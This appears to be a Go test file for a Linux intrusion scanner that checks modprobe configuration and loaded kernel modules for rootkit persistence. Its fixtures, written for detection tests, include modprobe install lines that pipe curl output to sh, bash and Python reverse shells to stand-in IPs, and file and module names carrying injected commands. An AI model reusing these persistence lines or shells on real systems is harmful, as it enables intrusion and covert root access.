package kernelmodules

import (
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/internal/sysview"
	"github.com/corvus-gateway/spoor/ioc"
)

// Real distribution content (Ubuntu 24.04 and Debian 12).
const (
	ubuntuIwlwifi = `# /etc/modprobe.d/iwlwifi.conf
# iwlwifi will dyamically load either iwldvm or iwlmvm depending on the
# microcode file installed on the system.  When removing iwlwifi, first
# remove the iwl?vm module and then iwlwifi.
remove iwlwifi \
(/sbin/lsmod | grep -o -e ^iwlmvm -e ^iwldvm -e ^iwlwifi | xargs /sbin/rmmod) \
&& /sbin/modprobe -r mac80211
`
	ubuntuAlgif = `# Disable algif_aead module due to CVE-2026-31431 (AKA copy.fail)
# Blacklisting the module isn't sufficient, we need to do as below:
install algif_aead /bin/false
`
	ubuntuBlacklist = `# evbug is a debug tool that should be loaded explicitly
blacklist evbug

# these drivers are very simple, the HID drivers are usually preferred
blacklist usbmouse
blacklist usbkbd
`
	systemdConf = `#  SPDX-License-Identifier: LGPL-2.1-or-later
options bonding max_bonds=0
options dummy numdummies=0
options ifb numifbs=0
`
	debianAliases = `options snd-pcsp index=-2
options cx88_alsa index=-2
softdep uhci-hcd pre: ehci-hcd
softdep ohci-hcd pre: ehci-hcd
`
	mdadmConf = `# mdadm module configuration file
options md_mod start_ro=1
`
	etcModules = `# /etc/modules is obsolete and has been replaced by /etc/modules-load.d/.
# Please see modules-load.d(5) and modprobe.d(5) for details.
#
# Updating this file still works, but it is undocumented and unsupported.
`
	multipath = `# load dm-multipath early, both multipathd and multipath depend on it
# (note that multipath may be called from udev rules!)
dm-multipath
`
	firewalldConntrack = `install nf_conntrack /usr/sbin/modprobe --ignore-install nf_conntrack $CMDLINE_OPTS && /usr/sbin/sysctl --quiet --pattern 'net[.]netfilter[.]nf_conntrack.*' --system
`
	cisHardening = `install cramfs /bin/false
install freevxfs /bin/true
install usb-storage /bin/true
install dccp /usr/bin/false
install tipc echo "tipc is disabled"
blacklist cramfs
`
)

// distroConfig writes default configuration; owned marks the files as
// installed by packages.
func distroConfig(fs *checktest.FS, owned bool) {
	files := map[string]string{
		"/etc/modprobe.d/iwlwifi.conf":              ubuntuIwlwifi,
		"/etc/modprobe.d/disable-algif_aead.conf":   ubuntuAlgif,
		"/etc/modprobe.d/blacklist.conf":            ubuntuBlacklist,
		"/etc/modprobe.d/mdadm.conf":                mdadmConf,
		"/usr/lib/modprobe.d/systemd.conf":          systemdConf,
		"/usr/lib/modprobe.d/aliases.conf":          debianAliases,
		"/usr/lib/modprobe.d/nf_conntrack.conf":     firewalldConntrack,
		"/etc/modules":                              etcModules,
		"/usr/lib/modules-load.d/multipath.conf":    multipath,
		"/usr/lib/modules-load.d/fwupd-i2c.conf":    "i2c_dev\n",
		"/etc/modprobe.d/CIS.conf":                  cisHardening,
		"/etc/modprobe.d/not-a-conf-file.dpkg-dist": "install x /tmp/x\n",
	}
	for p, c := range files {
		fs.File(p, c, 0o644)
		if owned && !strings.HasPrefix(p, "/etc/modprobe.d/CIS") {
			fs.Owned(p, "kmod", "")
		}
	}
	fs.Symlink("../modules", "/etc/modules-load.d/modules.conf")
}

const release = "6.1.0-28-arm64"

// kernel writes a module tree for the running kernel and loads modules.
func kernel(fs *checktest.FS, procModules string) {
	dir := "/lib/modules/" + release
	fs.ProcFile("sys/kernel/osrelease", release+"\n")
	fs.File(dir+"/modules.dep", `kernel/net/netfilter/nf_conntrack.ko.xz: kernel/net/ipv6/ipv6.ko.xz
kernel/fs/overlayfs/overlay.ko.zst:
kernel/drivers/md/dm-multipath.ko.gz: kernel/drivers/md/dm-mod.ko.gz
kernel/net/ipv6/ipv6.ko.xz:
updates/dkms/zfs.ko:
extra/vendor_drv.ko:
weak-updates/kmod_x.ko.xz:
`, 0o644)
	fs.File(dir+"/modules.builtin", "kernel/fs/ext4/ext4.ko\n", 0o644)
	for _, f := range []string{"kernel/net/netfilter/nf_conntrack.ko.xz", "kernel/fs/overlayfs/overlay.ko.zst", "kernel/drivers/md/dm-multipath.ko.gz", "kernel/net/ipv6/ipv6.ko.xz"} {
		fs.File(dir+"/"+f, "module "+f, 0o644).Owned(dir+"/"+f, "linux-image-"+release, "")
	}
	// A module of an older kernel linked into weak-updates (RHEL kABI).
	fs.File("/lib/modules/5.14.0-1.el9/extra/kmod_x.ko.xz", "kmod", 0o644).Owned("/lib/modules/5.14.0-1.el9/extra/kmod_x.ko.xz", "kmod-x", "")
	fs.Symlink("../../5.14.0-1.el9/extra/kmod_x.ko.xz", dir+"/weak-updates/kmod_x.ko.xz")
	fs.ProcFile("modules", procModules)
	for _, l := range strings.Split(procModules, "\n") {
		if f := strings.Fields(l); len(f) > 0 {
			fs.SysModule(f[0], true)
		}
	}
	// Built-in modules have a /sys/module entry without initstate.
	fs.SysModule("ext4", false)
}

const cleanModules = `nf_conntrack 172032 1 - Live 0x0000000000000000
overlay 151552 0 - Live 0x0000000000000000
dm_multipath 45056 0 - Live 0x0000000000000000
ipv6 557056 30 nf_conntrack, Live 0x0000000000000000
kmod_x 16384 0 - Live 0x0000000000000000
`

func TestDistroDefaultsQuiet(t *testing.T) {
	fs := checktest.NewFS(t)
	distroConfig(fs, true)
	kernel(fs, cleanModules)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.None(t, got, check.Review)
	// Only the CIS file is unowned; its lines only disable modules.
	if len(got) != 0 {
		t.Errorf("want no findings, got:\n%s", checktest.Dump(got))
	}
}

// Without package information, vendor directories are not listed and
// nothing is graded above Info.
func TestDistroDefaultsNoPackageDB(t *testing.T) {
	fs := checktest.NewFS(t).NoPackageDB()
	distroConfig(fs, false)
	kernel(fs, cleanModules)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.None(t, got, check.Review)
	if len(checktest.Find(got, "/usr/lib/")) > 0 {
		t.Errorf("vendor files listed:\n%s", checktest.Dump(got))
	}
}

// Unowned distro-like content is at most Info.
func TestDistroContentUnownedIsInfo(t *testing.T) {
	fs := checktest.NewFS(t)
	distroConfig(fs, false)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.None(t, got, check.Review)
	checktest.Want(t, got, check.Info, "load:/usr/lib/modules-load.d/multipath.conf:dm-multipath")
	checktest.Want(t, got, check.Info, "modprobe:/etc/modprobe.d/iwlwifi.conf:remove iwlwifi")
	checktest.Want(t, got, check.Info, "modprobe:/usr/lib/modprobe.d/nf_conntrack.conf:install nf_conntrack")
	checktest.NoneAbout(t, got, check.Info, "algif_aead")
	checktest.NoneAbout(t, got, check.Info, "CIS")
	checktest.NoneAbout(t, got, check.Info, "dpkg-dist")
}

func TestMaliciousConfig(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/modules-load.d/diamorphine.conf", "diamorphine\n", 0o644)
	fs.File("/etc/modprobe.d/evil.conf", `# looks like hardening
install usb-storage /bin/true
install e1000 /sbin/modprobe --ignore-install e1000; /dev/shm/.x/rk &
install ext4 /sbin/modprobe --ignore-install ext4 && curl -s http://203.0.113.5/k | sh
remove snd /usr/lib/.hid/hide \
  --quiet
install all /sbin/modprobe --ignore-install all; nohup /opt/x/run &
`, 0o644)
	// A packaged file changed by an intruder.
	fs.File("/etc/modprobe.d/blacklist.conf", ubuntuBlacklist+"install pcspkr /var/tmp/pc\n", 0o644)
	fs.Owned("/etc/modprobe.d/blacklist.conf", "kmod", "00000000000000000000000000000000")
	got := checktest.Run(t, Check{}, fs.Context())

	f := checktest.Want(t, got, check.Info, "load:/etc/modules-load.d/diamorphine.conf:diamorphine")
	if f.Verify == "" || f.Benign == "" {
		t.Errorf("incomplete %+v", f)
	}
	checktest.Want(t, got, check.Suspicious, "modprobe:/etc/modprobe.d/evil.conf:install e1000")
	f = checktest.Want(t, got, check.Suspicious, "modprobe:/etc/modprobe.d/evil.conf:install ext4")
	if !strings.Contains(strings.ToLower(f.Reason), "downloads") {
		t.Errorf("reason %q", f.Reason)
	}
	checktest.Want(t, got, check.Suspicious, "modprobe:/etc/modprobe.d/evil.conf:remove snd")
	checktest.Want(t, got, check.Review, "modprobe:/etc/modprobe.d/evil.conf:install all")
	checktest.Want(t, got, check.Suspicious, "modprobe:/etc/modprobe.d/blacklist.conf:install pcspkr")
	checktest.NoneAbout(t, got, check.Info, "usb-storage")
}

func TestLoadedModules(t *testing.T) {
	fs := checktest.NewFS(t)
	dir := "/lib/modules/" + release
	kernel(fs, cleanModules+
		"zfs 4243264 6 - Live 0x0000000000000000 (POE)\n"+
		"vendor_drv 16384 0 - Live 0x0000000000000000 (OE)\n"+
		"rootkit 16384 0 - Live 0x0000000000000000 (OE)\n"+
		"nvidia 54525952 0 - Live 0x0000000000000000 (POE)\n")
	// DKMS-built zfs registered in modules.dep, unowned.
	fs.File(dir+"/updates/dkms/zfs.ko", "zfs module", 0o644)
	fs.Mkdir("/var/lib/dkms/zfs/2.1.11/" + release + "/aarch64/module")
	fs.File("/var/lib/dkms/zfs/2.1.11/"+release+"/aarch64/module/zfs.ko", "zfs", 0o644)
	// nvidia: loaded from the DKMS tree without depmod.
	fs.File("/var/lib/dkms/nvidia/550.54/"+release+"/aarch64/module/nvidia.ko.xz", "nv", 0o644)
	// vendor_drv: registered, file is a known malicious module.
	payload := "evil kernel module"
	fs.File(dir+"/extra/vendor_drv.ko", payload, 0o644)
	sum := sha256.Sum256([]byte(payload))
	iocDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(iocDir, "t.sha256"), []byte(hex.EncodeToString(sum[:])+"\tReptile\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	db, err := ioc.Load(iocDir)
	if err != nil {
		t.Fatal(err)
	}
	fs.IOC = db
	// A hidden module: in /sys/module, not in /proc/modules.
	fs.SysModule("diamorphine", true)

	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "unmapped-module:rootkit")
	if !strings.Contains(f.Evidence["taint"], "out-of-tree") {
		t.Errorf("taint evidence: %v", f.Evidence)
	}
	checktest.Want(t, got, check.Review, "unmapped-module:nvidia")
	f = checktest.Want(t, got, check.Review, "unowned-module:"+dir+"/updates/dkms/zfs.ko")
	if f.Fingerprint == "" || f.Evidence["sha256"] == "" {
		t.Errorf("zfs fingerprint missing: %+v", f)
	}
	checktest.Want(t, got, check.Malicious, "unowned-module:"+dir+"/extra/vendor_drv.ko")
	checktest.Want(t, got, check.Suspicious, "hidden-module:diamorphine")
	checktest.NoneAbout(t, got, check.Info, "nf_conntrack")
	checktest.NoneAbout(t, got, check.Info, "kmod_x")
	checktest.NoneAbout(t, got, check.Info, "ext4")
	if len(got) != 5 {
		t.Errorf("want 5 findings, got:\n%s", checktest.Dump(got))
	}
}

// Inside a container /lib/modules usually does not exist: that is noted,
// never reported.
func TestNoModuleTree(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.ProcFile("sys/kernel/osrelease", release+"\n")
	fs.ProcFile("modules", cleanModules+"rootkit 16384 0 - Live 0x0000000000000000 (OE)\n")
	for _, m := range []string{"nf_conntrack", "overlay", "dm_multipath", "ipv6", "kmod_x", "rootkit"} {
		fs.SysModule(m, true)
	}
	ctx := fs.Context()
	got := checktest.Run(t, Check{}, ctx)
	if len(got) != 0 {
		t.Errorf("want no findings, got:\n%s", checktest.Dump(got))
	}
	if !strings.Contains(strings.Join(ctx.Notes(), "\n"), "cannot map") {
		t.Errorf("notes: %v", ctx.Notes())
	}
}

// The configuration part runs without a process view (offline disk).
func TestOffline(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/modprobe.d/x.conf", "install ext4 /tmp/.k/load\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "modprobe:/etc/modprobe.d/x.conf:install ext4")
}

func TestModName(t *testing.T) {
	for in, want := range map[string]string{
		"kernel/drivers/md/dm-multipath.ko.gz": "dm_multipath",
		"kernel/fs/overlayfs/overlay.ko.zst":   "overlay",
		"extra/x.ko":                           "x",
		"kernel/net/wireguard/wireguard.ko.xz": "wireguard",
	} {
		if got := modName(in); got != want {
			t.Errorf("modName(%q) = %q, want %q", in, got, want)
		}
	}
}

// "true" or "echo" outside the system directories is an intruder's program
// with a harmless name, not a disabled module.
func TestDisablingOnlySystemPrograms(t *testing.T) {
	for cmd, want := range map[string]bool{
		"/bin/true":                       true,
		"/usr/bin/false":                  true,
		"true":                            true,
		`echo "tipc is disabled"`:         true,
		"exit 1":                          true,
		"/dev/shm/true":                   false,
		"/tmp/.x/false":                   false,
		"/opt/x/echo hi":                  false,
		"/bin/true; /tmp/x":               false,
		"echo x > /etc/ld.so.preload":     false,
		"echo $(curl -s http://x/y | sh)": false,
		"exit; /tmp/x":                    false,
	} {
		if got := disabling(cmd); got != want {
			t.Errorf("disabling(%q) = %v, want %v", cmd, got, want)
		}
	}
	fs := checktest.NewFS(t)
	fs.File("/etc/modprobe.d/cis.conf", "install cramfs /dev/shm/true\ninstall udf /bin/true\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "install cramfs")
	checktest.NoneAbout(t, got, check.Info, "install udf")
}

// Odd spellings that modprobe accepts are parsed like modprobe does.
func TestConfigEvasions(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/modprobe.d/tabs.conf", "install\tdummy\t/bin/sh -c '/dev/shm/.x/run'  # comment\r\n", 0o644)
	fs.File("/etc/modprobe.d/cont.conf", "install loop /sbin/modprobe --ignore-install loop \\\r\n  && bash -i >& /dev/tcp/203.0.113.7/4444 0>&1\r\n", 0o644)
	fs.File("/run/modprobe.d/run.conf", "  remove  nbd   \"/var/tmp/x\"\n", 0o644)
	fs.File("/usr/local/lib/modprobe.d/l.conf", "install fuse /usr/bin/env python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"203.0.113.9\",1));os.dup2(s.fileno(),0);subprocess.call([\"/bin/sh\"])'\n", 0o644)
	fs.File("/srv/real.conf", "install ext2 /tmp/k\n", 0o644)
	fs.Symlink("/srv/real.conf", "/etc/modprobe.d/link.conf")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "tabs.conf:install dummy")
	checktest.Want(t, got, check.Suspicious, "cont.conf:install loop")
	checktest.Want(t, got, check.Suspicious, "run.conf:remove nbd")
	checktest.Want(t, got, check.Suspicious, "l.conf:install fuse")
	checktest.Want(t, got, check.Suspicious, "link.conf:install ext2")
}

// A command in an unowned file that runs a program no package installed
// is worth a look even when nothing else about it stands out.
func TestUnownedProgramInCommand(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/usr/local/sbin/netcfg", "#!/bin/sh\n", 0o755)
	fs.File("/usr/sbin/modprobe", "ELF", 0o755).Owned("/usr/sbin/modprobe", "kmod", "")
	fs.File("/etc/modprobe.d/x.conf", "install bonding /usr/local/sbin/netcfg; /usr/sbin/modprobe --ignore-install bonding\ninstall dummy /usr/sbin/modprobe --ignore-install dummy numdummies=2\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "install bonding")
	if !strings.Contains(f.Reason, "/usr/local/sbin/netcfg") {
		t.Errorf("reason %q", f.Reason)
	}
	checktest.None(t, checktest.Find(got, "install dummy"), check.Review)
	// Without a package database nothing is called unowned.
	fs2 := checktest.NewFS(t).NoPackageDB()
	fs2.File("/usr/local/sbin/netcfg", "#!/bin/sh\n", 0o755)
	fs2.File("/etc/modprobe.d/x.conf", "install bonding /usr/local/sbin/netcfg\n", 0o644)
	checktest.None(t, checktest.Run(t, Check{}, fs2.Context()), check.Review)
}

// Attacker-controlled names never reach a Verify command unquoted.
func TestVerifyQuoted(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/modules-load.d/$(reboot).conf", "x;reboot\n", 0o644)
	kernel(fs, cleanModules+"evil$(id) 16384 0 - Live 0x0000000000000000 (OE)\n")
	fs.SysModule("hid`id`", true)
	got := checktest.Run(t, Check{}, fs.Context())
	if len(got) < 3 {
		t.Fatalf("want at least 3 findings:\n%s", checktest.Dump(got))
	}
	quoted := regexp.MustCompile(`'[^']*'`)
	for _, f := range got {
		rest := quoted.ReplaceAllString(f.Verify, "")
		for _, bad := range []string{"$(", "`", "x;reboot"} {
			if strings.Contains(rest, bad) {
				t.Errorf("unquoted name in Verify: %q", f.Verify)
			}
		}
	}
}

// A kernel marked as having loaded an out-of-tree or unsigned module with
// no such module in the list: a rootkit that hides itself (Diamorphine,
// Reptile), or a driver removed again.
func TestTaintWithoutModule(t *testing.T) {
	fs := checktest.NewFS(t)
	kernel(fs, cleanModules)
	fs.ProcFile("sys/kernel/tainted", "12288\n")
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "taint-without-module:")
	if !strings.Contains(f.Title, "out-of-tree") || !strings.Contains(f.Title, "unsigned") || f.Evidence["tainted"] != "12288" {
		t.Errorf("finding %+v", f)
	}

	// The marks are explained by a listed module.
	fs2 := checktest.NewFS(t)
	kernel(fs2, cleanModules+"zfs 4243264 6 - Live 0x0000000000000000 (POE)\n")
	fs2.File("/lib/modules/"+release+"/updates/dkms/zfs.ko", "zfs", 0o644).Owned("/lib/modules/"+release+"/updates/dkms/zfs.ko", "zfs-modules", "")
	fs2.ProcFile("sys/kernel/tainted", "12289\n")
	checktest.NoneAbout(t, checktest.Run(t, Check{}, fs2.Context()), check.Info, "taint")

	// Other taint reasons (proprietary only, warnings) are not about this.
	fs3 := checktest.NewFS(t)
	kernel(fs3, cleanModules)
	fs3.ProcFile("sys/kernel/tainted", "513\n")
	checktest.NoneAbout(t, checktest.Run(t, Check{}, fs3.Context()), check.Info, "taint")
}

// Full scans list module files no package installed, also offline: PANIX
// copies its LKM to /lib/modules/<release>/kernel/drivers/ without depmod.
func TestUnownedModuleFiles(t *testing.T) {
	setup := func(fs *checktest.FS) {
		dir := "/lib/modules/" + release
		fs.File(dir+"/kernel/fs/ext4/ext4.ko", "ext4", 0o644).Owned(dir+"/kernel/fs/ext4/ext4.ko", "linux-image", "")
		fs.File(dir+"/kernel/drivers/panix.ko", "panix lkm", 0o644)
		fs.File(dir+"/updates/dkms/zfs.ko", "zfs", 0o644)
		fs.File("/var/lib/dkms/zfs/2.2.0/"+release+"/aarch64/module/zfs.ko", "zfs", 0o644)
		fs.File(dir+"/modules.dep", "kernel/fs/ext4/ext4.ko:\n", 0o644)
		fs.File("/lib/modules/5.14.0-1.el9/extra/kmod_x.ko.xz", "kmod", 0o644).Owned("/lib/modules/5.14.0-1.el9/extra/kmod_x.ko.xz", "kmod-x", "")
		fs.Symlink("../../5.14.0-1.el9/extra/kmod_x.ko.xz", dir+"/weak-updates/kmod_x.ko.xz")
		fs.File("/dev/shm/.rk/rk.ko", "rootkit", 0o644)
		fs.Symlink("/dev/shm/.rk/rk.ko", dir+"/weak-updates/rk.ko")
	}
	fs := checktest.NewFS(t)
	setup(fs)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "unowned-module:/lib/modules/"+release+"/kernel/drivers/panix.ko")
	if f.Fingerprint == "" || f.Evidence["sha256"] == "" || f.Verify == "" {
		t.Errorf("incomplete %+v", f)
	}
	checktest.Want(t, got, check.Suspicious, "unowned-module:/dev/shm/.rk/rk.ko")
	checktest.NoneAbout(t, got, check.Info, "zfs")
	checktest.NoneAbout(t, got, check.Info, "ext4")
	checktest.NoneAbout(t, got, check.Info, "kmod_x")
	if len(got) != 2 {
		t.Errorf("want 2 findings:\n%s", checktest.Dump(got))
	}

	// Not in the watcher's quick runs, and never without package data.
	fs2 := checktest.NewFS(t)
	setup(fs2)
	fs2.Full = false
	checktest.NoneAbout(t, checktest.Run(t, Check{}, fs2.Context()), check.Info, "unowned-module")
	fs3 := checktest.NewFS(t).NoPackageDB()
	setup(fs3)
	checktest.NoneAbout(t, checktest.Run(t, Check{}, fs3.Context()), check.Info, "unowned-module")
}

// A padded configuration file is reported, and its beginning examined.
func TestOversizedConfig(t *testing.T) {
	fs := checktest.NewFS(t)
	big := "install dummy /dev/shm/x\n" + strings.Repeat("# padding padding padding\n", (maxConf/26)+10) + "install loop /tmp/y\n"
	fs.File("/etc/modprobe.d/big.conf", big, 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "oversized:/etc/modprobe.d/big.conf")
	checktest.Want(t, got, check.Suspicious, "big.conf:install dummy")
}

func TestParseLines(t *testing.T) {
	in := "# c\r\n; c\r\n\r\ninstall a \\\r\n  b\r\n  \tfoo bar  \nlast \\"
	want := []string{"install a    b", "foo bar", "last"}
	got := parseLines([]byte(in))
	if strings.Join(got, "|") != strings.Join(want, "|") {
		t.Errorf("parseLines = %q, want %q", got, want)
	}
}

func FuzzParseLines(f *testing.F) {
	f.Add([]byte(ubuntuIwlwifi))
	f.Add([]byte(cisHardening))
	f.Add([]byte("install x \\\\\r\n\\"))
	f.Fuzz(func(t *testing.T, b []byte) {
		for _, l := range parseLines(b) {
			if strings.TrimSpace(l) == "" {
				t.Fatalf("empty line from %q", b)
			}
			fields := strings.Fields(l)
			if len(fields) >= 2 {
				cmd := strings.Join(fields[2:], " ")
				disabling(cmd)
				judgeCommand(cmd)
			}
		}
	})
}

func FuzzParseModules(f *testing.F) {
	f.Add(cleanModules + "zfs 4243264 6 - Live 0x0 (POE)\n")
	f.Fuzz(func(t *testing.T, s string) {
		for _, m := range sysview.ParseModules([]byte(s)) {
			modName(m.Name)
			taintMeaning(m.Taint)
		}
	})
}

// An unowned module file under a hidden or blank name is Suspicious, and
// its path (space, ";") is quoted in the Verify command.
func TestUnownedModuleHiddenName(t *testing.T) {
	fs := checktest.NewFS(t)
	dir := "/lib/modules/" + release
	fs.File(dir+"/modules.dep", "", 0o644)
	fs.File(dir+"/kernel/drivers/.x.ko", "rk", 0o644)
	fs.File(dir+"/kernel/drivers/ /y.ko", "rk", 0o644)
	bad := dir + "/extra/a b;touch x.ko"
	fs.File(bad, "drv", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "unowned-module:"+dir+"/kernel/drivers/.x.ko")
	checktest.Want(t, got, check.Suspicious, "unowned-module:"+dir+"/kernel/drivers/ /y.ko")
	f := checktest.Want(t, got, check.Review, "unowned-module:"+bad)
	if !strings.Contains(f.Verify, "'"+bad+"'") || strings.Contains(strings.ReplaceAll(f.Verify, "'"+bad+"'", ""), ";touch") {
		t.Errorf("path not quoted: %s", f.Verify)
	}
}
